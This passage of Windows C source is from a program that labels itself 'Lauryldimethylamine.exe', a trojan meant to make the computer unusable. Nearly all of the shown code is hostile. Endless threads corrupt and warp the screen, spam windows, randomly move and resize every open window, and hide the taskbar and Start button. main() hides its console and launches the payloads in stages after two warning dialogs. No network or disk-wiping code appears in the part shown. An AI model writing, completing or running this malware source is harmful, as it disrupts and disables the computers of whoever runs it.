            if (mask && rgnBytes > 0) {
                RGNDATA* rgnData = (RGNDATA*)HeapAlloc(hHeap, 0, rgnBytes);
                if (rgnData) {
                    GetRegionData(polyMask, rgnBytes, rgnData);
                    RECT* rects = (RECT*)rgnData->Buffer;
                    for (DWORD r = 0; r < rgnData->rdh.nCount; ++r) {
                        int left = max(0, (int)rects[r].left);
                        int top = max(0, (int)rects[r].top);
                        int right = min(w, (int)rects[r].right);
                        int bottom = min(h, (int)rects[r].bottom);
                        for (int py = top; py < bottom; ++py) {
                            for (int px = left; px < right; ++px) {
                                mask[py * w + px] = 1;
                            }
                        }
                    }
                    HeapFree(hHeap, 0, rgnData);
                }
            }

            for (int i = 0; i < w * h; ++i) {
                if (mask && mask[i]) {
                    DWORD p = pixels[i];
                    pixels[i] = 0xFF000000 | (p & 0x00FFFFFF);
                }
                else {
                    pixels[i] = 0x00000000;
                }
            }

            if (mask) HeapFree(hHeap, 0, mask);
            if (polyMask) DeleteObject(polyMask);
            HeapFree(hHeap, 0, aPoints);
        }

        POINT ptSrc = { 0, 0 };
        POINT ptDst = { 0, 0 };
        SIZE sizeWnd = { w, h };
        BLENDFUNCTION blend = {};
        blend.BlendOp = AC_SRC_OVER;
        blend.SourceConstantAlpha = 255;
        blend.AlphaFormat = AC_SRC_ALPHA;

        UpdateLayeredWindow(hwnd, hdcScreen, &ptDst, &sizeWnd, hdcMem, &ptSrc, 0, &blend, ULW_ALPHA);
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_SHOWWINDOW | SWP_NOSIZE | SWP_NOMOVE);

        SelectObject(hdcMem, oldBmp);
        DeleteObject(hBmp);
        DeleteDC(hdcMem);
        ReleaseDC(NULL, hdcScreen);

        t += 1.0f;
        Sleep(16);
    }
}

DWORD WINAPI payload3(LPVOID lpParam) {
    int time = GetTickCount();
    int w = GetSystemMetrics(0);
    int h = GetSystemMetrics(1);
    RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0;; i++, i %= 100) {
        HDC hdc = GetDC(NULL);
        HDC hdcdc = CreateCompatibleDC(hdc);
        HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
        SelectObject(hdcdc, hbm);
        BitBlt(hdcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        GetBitmapBits(hbm, w * h * 4, data);
        int v = 0;
        BYTE byte = 0;
        if ((GetTickCount() * time) > 6)
            byte = randy() % 0xff;
        for (int i = 0; w * h > i; i++) {
            if (i % h == 0 && randy() % 256 == 0)
                v = randy() % 200;
            ((BYTE*)(data + i))[(v % 255)] += ((BYTE*)(data + i + v))[v] ^ byte;
        }
        SetBitmapBits(hbm, w * h * 4, data);
        BitBlt(hdc, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
        DeleteObject(hbm);
        DeleteObject(hdcdc);
        DeleteObject(hdc);
    }
    return 0;
}


DWORD WINAPI payload3or1(LPVOID lpParam) {
    HDC hdcScreen = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = { 0 };
    RGBQUAD* rgbScreen = NULL;
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h; 

    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&rgbScreen, NULL, 0);
    HGDIOBJ hOldBmp = SelectObject(hdcMem, hbmTemp);
    ReleaseDC(NULL, hdcScreen);

    int t = 0;
    for (;;)
    {
        hdcScreen = GetDC(NULL);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        for (int y = 0; y < h; y++)
        {
            int offsetX = (int)(sin((float)t / 35.0f + (float)y / 35.0f) * (cos((float)t / 35.0f) * 15.0f));
            BitBlt(hdcMem, 0, y, w, 1, hdcMem, offsetX, y, SRCCOPY);
        }
        // why use these without layered window while a neptunium recreation?
        for (int x = 0; x < w; x++)
        {
            int offsetY = (int)(cos((float)t / 35.0f + (float)x / 35.0f) * (sin((float)t / 35.0f) * 15.0f));
            BitBlt(hdcMem, x, 0, 1, h, hdcMem, x, offsetY, SRCCOPY);
        }
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdcScreen);
        t++;
        Sleep(10);
    }
    SelectObject(hdcMem, hOldBmp);
    DeleteObject(hbmTemp);
    DeleteDC(hdcMem);
    return 0;
}

DWORD WINAPI payload4(LPVOID lpParam) {
    HDC desk = GetDC(0); HWND wnd = GetDesktopWindow();
    int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
    BITMAPINFO bmi = { 40, sw, sh, 1, 24 };
    PRGBTRIPLE rgbtriple;
    for (;;) {
        desk = GetDC(0);
        HDC deskMem = CreateCompatibleDC(desk);
        HBITMAP scr = CreateDIBSection(desk, &bmi, 0, (void**)&rgbtriple, 0, 0);
        SelectObject(deskMem, scr);
        BitBlt(deskMem, 0, 0, sw, sh, desk, 0, 0, SRCCOPY);
        for (int i = 0; i < sw * sh; i++) {
            int x = i % sw, y = i / sh, t = y ^ y | x;
            rgbtriple[i].rgbtRed += (GetRValue(i) * x) / 10000;
            rgbtriple[i].rgbtGreen += (GetGValue(i) * y) / 10000;
            rgbtriple[i].rgbtBlue += (GetBValue(i) * (x + y)) / 10000;
        }
        BitBlt(desk, 0, 0, sw, sh, deskMem, 0, 0, SRCCOPY);
        for (int y = 0; y < sh; y += 70) {
            BitBlt(desk, rand() % 21 - 10, y, sw, 70, desk, 0, y, SRCCOPY);
        }
        for (int x = 0; x < sw; x += 70) {
            BitBlt(desk, x, rand() % 21 - 10, 70, sh, desk, x, 0, SRCCOPY);
        }
        ReleaseDC(wnd, desk);
        DeleteDC(desk);
        DeleteDC(deskMem);
        DeleteObject(scr);
        DeleteObject(wnd);
        DeleteObject(rgbtriple);
        DeleteObject(&sw);
        DeleteObject(&sh);
        DeleteObject(&bmi);
    }
}

DWORD WINAPI payload4or1(LPVOID lpParam) {
    int width = GetSystemMetrics(0);
    int height = GetSystemMetrics(1);
    HDC screenDC = GetDC(0);
    HDC memDC = CreateCompatibleDC(screenDC);
    HBITMAP memBmp = CreateCompatibleBitmap(screenDC, width, height);
    SelectObject(memDC, memBmp);
    float angle = 0.0f;
    while (true) {
        screenDC = GetDC(0);
        BitBlt(memDC, 0, 0, width, height, screenDC, 0, 0, SRCCOPY);
        for (int x = 0; x < width; x++) {
            int offset = (20 * sin(angle + x * 0.03f));
            BitBlt(screenDC, 0, x, width, 1, memDC, offset, x, SRCCOPY);
        }
        angle += 0.7f;
        ReleaseDC(0, screenDC);
        DeleteDC(screenDC);
    }
    return 0;
}


static DWORD Xorshift32_State = 1;

VOID Xorshift32_Seed(DWORD dwSeed)
{
    Xorshift32_State = max(dwSeed, 1);
}

DWORD Xorshift32()
{
    DWORD x = Xorshift32_State;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    Xorshift32_State = x;
    return x;
}

DWORD WINAPI payload5(LPVOID lv)
{
    int w = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int h = GetSystemMetrics(SM_CYVIRTUALSCREEN);

    for (;;)
    {
        HDC hdc = GetDC(NULL);

        INT rx = Xorshift32() % w;

        BitBlt(hdc, rx, Xorshift32() % 10, 100, h, hdc, rx, Xorshift32() % 10, Xorshift32() % 2 == 0 ? SRCPAINT : SRCAND);

        ReleaseDC(NULL, hdc);

        if (!(Xorshift32() % 0xFF)) InvalidateRect(NULL, NULL, TRUE);
    } lv;
}

DWORD WINAPI payload5or1(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmpi = { 0 };
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(bmpi);
    bmpi.bmiHeader.biWidth = screenWidth;
    bmpi.bmiHeader.biHeight = screenHeight;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;


    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);

    INT i = 0;

    while (1)
    {
        hdc = GetDC(NULL);
        StretchBlt(hdcCopy, 0, 0, screenWidth, screenHeight, hdc, 0, 0, screenWidth, screenHeight, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < screenWidth; x++)
        {
            for (int y = 0; y < screenHeight; y++)
            {
                int index = y * screenWidth + x;

                int fx = i * (x + y);
                int sat = i * (x + y);

                rgbquadCopy = rgbquad[index];

                hslcolor = Colors::rgb2hsl(rgbquadCopy);
                hslcolor.h = fmod(fx / 10000.f + y / screenHeight * .2f, 1.f);
                hslcolor.s = fmod(sat / 9000.f + y / screenHeight * .2f, 1.f);
                if (hslcolor.l > 0.7f) {
                    hslcolor.l += 0.2f;
                }

                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }

        i++;

        StretchBlt(hdc, 0, 0, screenWidth, screenHeight, hdcCopy, 0, 0, screenWidth, screenHeight, SRCCOPY);
        ReleaseDC(NULL, hdc);
        DeleteDC(hdc);
    }
}

DWORD WINAPI payload6(LPVOID lpParam) {
    int i = 1;
    int v = 90;
    while (1) {
        int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
        BITMAPINFO bmi = { 40, w, h, 1, 24 };
        PRGBQUAD prgbScreen = { 0 };
        bmi.bmiHeader = { sizeof(BITMAPINFOHEADER), w, h, 1, 32 };
        HDC hdc = GetDC(0), hcdc = CreateCompatibleDC(hdc);
        HBITMAP hBitmap = CreateDIBSection(hdc, &bmi, 0, (void**)&prgbScreen, 0, 0);
        SelectObject(hcdc, hBitmap);
        BitBlt(hcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        for (int x = 0; x < w; x += 100) {
            for (int y = 0; y < h; y += 100) {
                StretchBlt(hcdc, x, y, 100, 100, hcdc, x, y, v, v, SRCCOPY);
                i++;
                v++;
                if (v > 100) v = 90;
                if (i > 100) i = 1;
            }
        }
        BitBlt(hdc, 0, 0, w, h, hcdc, 0, 0, SRCCOPY);
        ReleaseDC(0, hdc); ReleaseDC(0, hcdc);
        DeleteObject(hBitmap);
        DeleteDC(hcdc); DeleteDC(hdc);
    }
}


DWORD WINAPI payload6or1(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int w = GetSystemMetrics(0);
    int h = GetSystemMetrics(1);
    BITMAPINFO bmpi = { 0 };
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(bmpi);
    bmpi.bmiHeader.biWidth = w;
    bmpi.bmiHeader.biHeight = h;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;

    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);

    INT i = 0, xxx = 0;

    while (1)
    {
        hdc = GetDC(NULL);
        StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < w; x++)
        {
            for (int y = 0; y < h; y++)
            {
                int index = y * w + x;

                INT FX = (sin(y / 3.f / (1 + i)) + sin(x / 3.f / (1 + i))) * i * 10;

                rgbquadCopy = rgbquad[index];

                hslcolor = Colors::rgb2hsl(rgbquadCopy);

                hslcolor.h = (FLOAT)fmod((DOUBLE)hslcolor.h + (DOUBLE)FX / 25000.0 + 0.09, 1.0);
                hslcolor.s = 1.f;

                if (hslcolor.l < .4f)
                {
                    hslcolor.l += .2f;
                }

                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }
        for (int i = 0; i < w * 2; i++) {
            xxx = sin(i / 75.f) * i;
            BitBlt(hdcCopy, 0, i, w, 1, hdcCopy, xxx, i, SRCCOPY);
        }
        for (int i = 0; i < h * 2; i++) {
            xxx = sin(i / 75.f) * i;
            BitBlt(hdcCopy, i, 0, 1, h, hdcCopy, i, xxx, SRCCOPY);
        }
        i++;
        if (i > 15) i = 0;
        StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
        ReleaseDC(NULL, hdc);
        DeleteDC(hdc);
    }

    return 0x00;
}


DWORD WINAPI payload7(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmpi = { 0 };
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(bmpi);
    bmpi.bmiHeader.biWidth = screenWidth;
    bmpi.bmiHeader.biHeight = screenHeight;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;


    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);

    INT i = 0;
    double angle = 0.f;

    while (1)
    {
        hdc = GetDC(NULL);
        StretchBlt(hdcCopy, 0, 0, screenWidth, screenHeight, hdc, 0, 0, screenWidth, screenHeight, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < screenWidth; x++)
        {
            for (int y = 0; y < screenHeight; y++)
            {
                int index = y * screenWidth + x;

                int cx = (x - (screenWidth / 2));
                int cy = (y - (screenHeight / 2));

                int zx = cos(angle) * cx - sin(angle) * cy;
                int zy = sin(angle) * cx + cos(angle) * cy;

                INT fx = asin(sin(i / (1 + sin(zx) * 1000))) * cos(zy / 25.f) * 100;

                rgbquadCopy = rgbquad[index];

                hslcolor = Colors::rgb2hsl(rgbquadCopy);

                hslcolor.h = (FLOAT)fmod((DOUBLE)hslcolor.h + (DOUBLE)(fx) / 100.0 + 0.09, 1.0);
                hslcolor.s = 1.f;
                if (hslcolor.l < 0.4f) {
                    hslcolor.l += (FLOAT)fmod((DOUBLE)hslcolor.h + (DOUBLE)(fx) / 100.0 + 0.09, 1.0);
                }

                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }

        i++;
        angle += 0.01f;

        StretchBlt(hdc, 0, 0, screenWidth, screenHeight, hdcCopy, 0, 0, screenWidth, screenHeight, SRCCOPY);

        ReleaseDC(NULL, hdc);
        DeleteDC(hdc);
    }
}

DWORD WINAPI payload7or1(LPVOID lpParam) {
    int blocksize = 80, increment = 40;
    POINT point[3];
    while (true) {
        HDC hdc = GetDC(0);
        HDC hcdc = CreateCompatibleDC(hdc);
        int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
        BITMAPINFO bmi = { 0 };
        PRGBQUAD rgbScreen = { 0 };
        bmi.bmiHeader = { sizeof(BITMAPINFOHEADER), w, h, 1, 32 };
        HBITMAP hBitmap = CreateDIBSection(hdc, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
        SelectObject(hcdc, hBitmap);
        BitBlt(hcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        for (int x = 0; x <= w; x += blocksize) {
            for (int y = 0; y <= h; y += blocksize) {
                int rndx = x + (-1 + rand() % 5), rndy = y + (-1 + rand() % 5);
                int rndx2 = x + (-1 + rand() % 5), rndy2 = y + (-1 + rand() % 5);
                int luckynum = 1 + rand() % 10, rop = SRCCOPY;
                if (luckynum == 5) { rop = SRCCOPY; }
                else if (luckynum == 10) { rop = SRCCOPY; }
                StretchBlt(hcdc, rndx, rndy, blocksize, blocksize, hcdc, rndx2, rndy2, blocksize, blocksize, rop);
            }
        }
        for (int i = 0; i < w * h; i++) {
            // i aint adding rgbquad here
        }
        if (rand() % 8 >= 5) { BitBlt(hcdc, -1, 0, w, h, hcdc, 0, 0, !(rand() % 2) ? SRCCOPY : SRCCOPY); }
        if (rand() % 6 >= 4) {
            if (rand() % 10 >= 6) {
                point[0].x = increment; point[0].y = -increment;
                point[1].x = w + increment; point[1].y = increment;
                point[2].x = -increment; point[2].y = h - increment;
            }
            else {
                point[0].x = -increment; point[0].y = increment;
                point[1].x = w - increment; point[1].y = -increment;
                point[2].x = increment; point[2].y = h + increment;
            }
            PlgBlt(hcdc, point, hcdc, 0, 0, w, h, 0, 0, 0);
        }
        BitBlt(hdc, 0, 0, w, h, hcdc, 0, 0, SRCCOPY);
        ReleaseDC(0, hdc); ReleaseDC(0, hcdc);
        DeleteObject(hBitmap);
        DeleteDC(hcdc); DeleteDC(hdc);
        blocksize += 5; if (blocksize >= 200) { blocksize = 80; }
    }
    return 0;
}

DWORD WINAPI payload8(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
    INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    BITMAPINFO bmi = { 0 };
    PRGBQUAD rgbScreen = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
    SelectObject(hdcMem, hbmTemp);
    int radius = 9.4f;
    double angle = 0;
    for (;;) {
        hdcScreen = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        for (INT i = 0; i < w * h; i++) {
            INT x = i % w, y = i / w;
            rgbScreen[i].r += GetRValue(x ^ y | i & 2) * 10;
            rgbScreen[i].g += GetGValue(x | y & i ^ 4) * 10;
            rgbScreen[i].b += GetBValue(x & y ^ i) * 10;
        }
        float x = cosf(angle) * radius, y = sinf(angle) * radius;
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, x, y, !(rand() % 2) ? SRCPAINT : SRCAND);
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, x, -y, SRCCOPY);
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, -x, y, !(rand() % 2) ? SRCAND : SRCPAINT);
        ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
        angle = fmod(angle + M_PI / radius, M_PI * radius);
    }
}

DWORD WINAPI payload8or1(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(0);
        HDC hdcCopy = CreateCompatibleDC(hdc);
        int w = GetSystemMetrics(0);
        int h = GetSystemMetrics(1);
        HBITMAP bmp = CreateCompatibleBitmap(hdc, w, h);
        SelectObject(hdcCopy, bmp);
        BitBlt(hdcCopy, rand() % 10, rand() % 10, w, h, hdc, rand() % 10, rand() % 10, SRCPAINT);
        BitBlt(hdcCopy, rand() % 10, rand() % 10, w, h, hdc, rand() % 10, rand() % 10, SRCAND);
        BLENDFUNCTION blur = { 0, 0, 32, 0 };
        AlphaBlend(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, blur);
        ReleaseDC(0, hdc);
        DeleteDC(hdcCopy);
        DeleteObject(bmp);
    }
}

DWORD WINAPI payload9(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hcdc = CreateCompatibleDC(hdc);

    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    LPCSTR text[5] = {
        "Lauryldimethylamine.exe",
        "x0ranix",
        "sinion...",
        "you fked up...",
        "Sod...",
    };

    while (1)
    {
        HDC hdc = GetDC(NULL);
        HBITMAP hBitmap = CreateCompatibleBitmap(hdc, w, h);
        SelectObject(hcdc, hBitmap);

        BitBlt(hcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        SetBkColor(hcdc, 1);
        SetTextColor(hcdc, Hue(1));

        HFONT font = CreateFontA(25 + rand() % 35, 0, 36 - rand() % 72, 0, FW_NORMAL, 0, 0, 0, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, FF_DONTCARE, "Comic Sans MS");
        SelectObject(hcdc, font);

        int tmp = rand() % 5;
        TextOutA(hcdc, rand() % w, rand() % h, text[tmp], lstrlenA(text[tmp]));

        BitBlt(hdc, 0, 0, w, h, hcdc, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdc);
        DeleteObject(font);
        DeleteObject(hBitmap);
        Sleep(1);
    }
}

DWORD WINAPI payload9or1(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(0);
        int w = GetSystemMetrics(0);
        int h = GetSystemMetrics(1);
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(hdc, brush);
        BitBlt(hdc, 0, 0, w, h, hdc, 0, 0, PATINVERT);
        DeleteObject(brush);
        ReleaseDC(0, hdc);
    }
}

DWORD WINAPI payload9or2(LPVOID lpParam) {
    int x = GetSystemMetrics(SM_CXSCREEN);
    int y = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        for (int ys = 0; ys < y; ys += 50) {
            HDC hdc = GetDC(0);
            BitBlt(hdc, 10, ys, x, 50, hdc, 0, ys, SRCCOPY);
            ys += 50;
            BitBlt(hdc, -10, ys, x, 50, hdc, 0, ys, SRCCOPY);
            ReleaseDC(0, hdc);
            Sleep(10);
        }
    }
}

DWORD WINAPI payload9or3(LPVOID lpParam) {
    int x = GetSystemMetrics(SM_CXSCREEN);
    int y = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        for (int xs = 0; xs < x; xs += 50) {
            HDC hdc = GetDC(0);
            BitBlt(hdc, xs, 10, 50, y, hdc, xs, 0, SRCCOPY);
            xs += 50;
            BitBlt(hdc, xs, -10, 50, y, hdc, xs, 0, SRCCOPY);
            ReleaseDC(0, hdc);
            Sleep(10);
        }
    }
}

DWORD WINAPI payload10(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(NULL);
        int w = GetSystemMetrics(SM_CXSCREEN);
        int h = GetSystemMetrics(SM_CYSCREEN), rx = rand() % w;
        BitBlt(hdc, rx, 10 - rand() % 21, 100, h, hdc, rx, 0, SRCPAINT);
        BitBlt(hdc, 10 - rand() % 21, rx, w, 100, hdc, 0, rx, SRCAND);
        BitBlt(hdc, 10 - rand() % 21, rx, w, 100, hdc, 0, rx, SRCPAINT);
        BitBlt(hdc, rx, 10 - rand() % 21, 100, h, hdc, rx, 0, SRCAND);
        ReleaseDC(NULL, hdc);
        if ((rand() % 100 + 1) % 25 == 0) InvalidateRect(0, 0, 0);
    }
}

DWORD WINAPI payload10or1(LPVOID lpParam) {
    HDC desk = GetDC(0); HWND wnd = GetDesktopWindow();
    int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
    BITMAPINFO bmi = { 40, sw, sh, 1, 24 };
    PRGBTRIPLE rgbtriple;
    for (;;) {
        desk = GetDC(0);
        HDC deskMem = CreateCompatibleDC(desk);
        HBITMAP scr = CreateDIBSection(desk, &bmi, 0, (void**)&rgbtriple, 0, 0);
        SelectObject(deskMem, scr);
        BitBlt(deskMem, 0, 0, sw, sh, desk, 0, 0, SRCCOPY);
        for (int i = 0; i < sw * sh; i++) {
            int x = i % sw, y = i / sh, t = y ^ y | x;
            rgbtriple[i].rgbtRed += (x * y) / 10;
            rgbtriple[i].rgbtGreen += (x ^ y) / 10;
            rgbtriple[i].rgbtBlue += (x & y) / 10;
        }
        BitBlt(desk, 0, 0, sw, sh, deskMem, 0, 0, SRCCOPY);
        ReleaseDC(wnd, desk);
        DeleteDC(desk); DeleteDC(deskMem); DeleteObject(scr); DeleteObject(wnd); DeleteObject(rgbtriple); DeleteObject(&sw); DeleteObject(&sh); DeleteObject(&bmi);
    }
}


LRESULT CALLBACK WndProc2(HWND h, UINT m, WPARAM w, LPARAM l)
{
    if (m == WM_DESTROY) PostQuitMessage(0);
    return DefWindowProc(h, m, w, l);
}

DWORD WINAPI payloadspam(LPVOID lpParam)
{
    HINSTANCE h = GetModuleHandle(0);
    WNDCLASSA wc = { 0 };
    wc.lpfnWndProc = WndProc2;
    wc.hInstance = h;
    wc.lpszClassName = "nowhere";
    RegisterClassA(&wc);
    srand((unsigned)time(0));

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    MSG msg;
    for (;;)
    {
        int x = rand() % (sw - 500);
        int y = rand() % (sh - 500);
        int width = 400 + (rand() % 1000);
        int height = 150 + (rand() % 650);

        HWND w = CreateWindowExA(
            0,
            "nowhere",
            "" + rand() % 256,
            WS_OVERLAPPEDWINDOW | WS_VISIBLE,
            x,
            y,
            width,
            height,
            0,
            0,
            h,
            0
        );

        Sleep(rand() % 5000);
        while (PeekMessage(&msg, 0, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    }
    return 0;
}

static int screenW, screenH;
BOOL CALLBACK MoveWindowProc(HWND hwnd, LPARAM lParam) {
    if (!IsWindowVisible(hwnd) || IsIconic(hwnd))
        return TRUE;
    int x = rand() % screenW;
    int y = rand() % screenH;
    int w = (rand() % (screenW / 2)) + 100;
    int h = (rand() % (screenH / 2)) + 100;
    SetWindowPos(hwnd, NULL, x, y, w, h, SWP_NOZORDER | SWP_NOACTIVATE);
    return TRUE;
}
DWORD WINAPI WindowPlaceAndResize(LPVOID lpParam) {
    screenW = GetSystemMetrics(SM_CXSCREEN);
    screenH = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned)time(NULL));
    while (1) {
        EnumWindows(MoveWindowProc, 0);
        Sleep(100);
    }
    return 0;
}

DWORD WINAPI notaskbar(LPVOID lpParam)
{
    HWND hShellWnd = FindWindowW(L"Shell_TrayWnd", NULL);
    if (!hShellWnd) {
        return 0;
    }
    HWND hStartBtn = FindWindowExW(hShellWnd, NULL, L"Button", NULL);
    if (hStartBtn) {
        ShowWindow(hStartBtn, SW_HIDE);
    }
    HWND hReBar = FindWindowExW(hShellWnd, NULL, L"ReBarWindow32", NULL);
    if (hReBar) {
        HWND hTaskSw = FindWindowExW(hReBar, NULL, L"MSTaskSwWClass", NULL);
        if (hTaskSw) {
            ShowWindow(hTaskSw, SW_HIDE);
        }
    }
    HWND hTrayNotify = FindWindowExW(hShellWnd, NULL, L"TrayNotifyWnd", NULL);
    if (hTrayNotify) {
        ShowWindow(hTrayNotify, SW_HIDE);
    }
    RedrawWindow(hShellWnd, NULL, NULL, RDW_INVALIDATE | RDW_UPDATENOW | RDW_ALLCHILDREN);
    return 69420;
}

int main() {
    HWND scw = GetConsoleWindow();
    ShowWindow(scw, SW_HIDE);
    if (MessageBoxW(NULL, L"this is a malware\nthis trojan will harm your computer and make it unuseable.\nyou sure you want to execute it?", L"Lauryldimethylamine.exe", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
    {
        ExitProcess(0);
    }
    else
    {
        if (MessageBoxW(NULL, L"THIS IS THE FINAL WARNING\n\r\nif you pressed Yes then keep in mind your Computer is going to be Destroyed.\ni am not responsible for any damages.\n\r\nare you sure you want to run this?", L"Lauryldimethylamine.exe", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
        {
            ExitProcess(0);
        }
        CreateThread(0, 0, notaskbar, 0, 0, 0);
        CreateThread(0, 0, WindowPlaceAndResize, 0, 0, 0);
        CreateThread(0, 0, payloadspam, 0, 0, 0);
        HANDLE thread1 = CreateThread(0, 0, payload1, 0, 0, 0);
        HANDLE thread1or2 = CreateThread(0, 0, payload1_2, 0, 0, 0);
        HANDLE threadRe = CreateThread(0, 0, payload1Re, 0, 0, 0);
        sound1();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread1, 0);
        CloseHandle(thread1);
        TerminateThread(thread1or2, 0);
        CloseHandle(thread1or2);
        TerminateThread(threadRe, 0);
        CloseHandle(threadRe);
        HANDLE thread2or1 = CreateThread(0, 0, postpayload2, 0, 0, 0);
        HANDLE thread2or2 = CreateThread(0, 0, Layered2, 0, 0, 0);
        sound2();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread2or1, 0);
        CloseHandle(thread2or1);
        TerminateThread(thread2or2, 0);
        CloseHandle(thread2or2);
        HANDLE threadPOST = CreateThread(0, 0, voltizerpost3, 0, 0, 0);
        HANDLE thread3or1 = CreateThread(0, 0, payload3, 0, 0, 0);
        HANDLE thread3or2 = CreateThread(0, 0, payload3or1, 0, 0, 0);
        sound3();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread3or1, 0);
        CloseHandle(thread3or1);
        TerminateThread(thread3or2, 0);
        CloseHandle(thread3or2);
        HANDLE thread4or1 = CreateThread(0, 0, payload4, 0, 0, 0);
        HANDLE thread4or2 = CreateThread(0, 0, payload4or1, 0, 0, 0);
        sound4();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread4or1, 0);
        CloseHandle(thread4or1);
        TerminateThread(thread4or2, 0);
        CloseHandle(thread4or2);
        HANDLE thread5or1 = CreateThread(0, 0, payload5, 0, 0, 0);
